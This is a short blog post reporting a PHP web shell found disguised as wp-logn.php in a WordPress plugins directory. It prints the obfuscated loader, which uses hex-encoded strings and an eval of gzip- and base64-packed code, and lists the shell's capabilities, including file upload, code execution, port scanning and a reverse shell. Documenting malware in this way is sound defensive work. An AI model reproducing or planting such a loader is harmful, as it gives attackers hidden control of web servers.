---
title: "A CMSmap WordPress shell variant hidden as wp-logn.php"
description: "A variant of the CMSmap PHP web shell disguised as wp-logn.php in the WordPress plugins folder: its login page and what it lets an attacker do on the server."
date: "2021-02-09T18:46:00+00:00"
updated: "2021-03-15T18:47:47+00:00"
categories: ["wp"]
tags: ["Malware", "PHP"]
image: "/blog/media/2021/03/shell.png"
---

Noticed a file named wp-logn.php file in the plugins directory that was trying to pass as a WordPress plugin, with the following code:

```
<?php
$password='will';
$shellname='will';
$myurl=null;
error_reporting(0);
@set_time_limit(0);
    function Class_UC_key($string){
		$array = strlen (trim($string));
		$debuger = '';
		for($one = 0;$one < $array;$one+=2) {
			$debuger .= pack ("C",hexdec (substr ($string,$one,2)));
		}
		return $debuger;
	}
header("content-Type: text/html; charset=gb2312");
$filename=Class_UC_key("2470617373776F72643D27").$password.
Class_UC_key("273B247368656C6C6E616D653D27").$Username.
Class_UC_key("273B246D7975726C3D27").$Url.
Class_UC_key("273B6576616C28677A756E636F6D7072657373286261736536345F6465636F64652827").'eJzsvfl3XMdxKPwzdI7+h6vrMe+MNBjMYCMJcCCCWEhQIABhISUSPPNmuRhcYmbueBYsJPHHyHxJFFk5FimSWrhJJGVJpCTSIkXJOkriKI7zHH3Ke7ET2/GS81VVL7fvNhhQUhyfI9kS5nZXV3dXd1dXVVdX27lMvZGtNaY8f8Dk7fBIg==\')));';
$PHP=Create_Function('',$filename);$PHP();?>
```

Upon opening it in the browser the following login page pops up, the password in our case was **will**

![](/blog/media/2021/03/login-1024x545.png)

This pretty basic PHP web shell was written in Chinese and it offers general shell functionality:

- view server information
- upload and modify files
- execute PHP and SQL code
- Scan ports
- Reverse shell

- [![](/blog/media/2021/03/upload-1024x509.png)](/blog/media/2021/03/upload.png)
- [![](/blog/media/2021/03/php-1024x506.png)](/blog/media/2021/03/php.png)
- [![](/blog/media/2021/03/sql-1024x509.png)](/blog/media/2021/03/sql.png)
- [![](/blog/media/2021/03/shell-1024x492.png)](/blog/media/2021/03/shell.png)
